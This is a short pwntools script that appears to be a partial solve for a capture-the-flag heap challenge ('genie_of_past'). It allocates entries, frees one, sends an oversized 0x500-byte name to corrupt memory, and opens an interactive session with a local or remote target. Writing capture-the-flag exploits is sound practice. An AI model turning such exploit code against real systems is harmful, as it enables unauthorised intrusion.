from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./genie_of_past_patched"
exe = ELF(_path)
libc = ELF("./libc-2.31.so")
context.arch = 'amd64'

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

chall = conn()

def _op(_rgx, _data):
    chall.sendafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _new(_name):
    _op(b'>', b'1\n')
    _op(b'user:', _name)

def _del(_idx):
    _op(b'>', b'2\n')
    _op(b'delete:', str(_idx).encode() + b'\n')

def _list():
    _op(b'>', b'4\n')

def main():
    for i in range(5):
        _new(b'hehe\n')
    _del(0)
    _new(b'a' * 0x500 + b'\n')
    _list()
    check()

if __name__ == "__main__":
    main()
